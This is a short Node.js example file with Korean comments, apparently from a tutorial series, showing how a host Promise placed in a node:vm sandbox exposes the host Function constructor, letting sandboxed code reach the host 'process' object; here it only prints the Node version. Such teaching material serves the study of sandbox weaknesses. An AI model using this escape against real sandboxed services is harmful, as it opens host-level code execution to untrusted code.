/**
 * 호스트 Promise를 통한 탈출
 *
 * 실행: node examples/part5/5-2/5-2-8-promise-escape.js
 */
import vm from 'node:vm';

const sandbox = Object.create(null);
sandbox.hostPromise = Promise.resolve(42);
const context = vm.createContext(sandbox);

// 호스트 Promise의 constructor → 호스트 Function → 탈출
const version = vm.runInContext(`
  const HostFunction = hostPromise.constructor.constructor;
  HostFunction('return process')().version;
`, context);
console.log('Promise 경유 탈출:', version); // v24.13.0
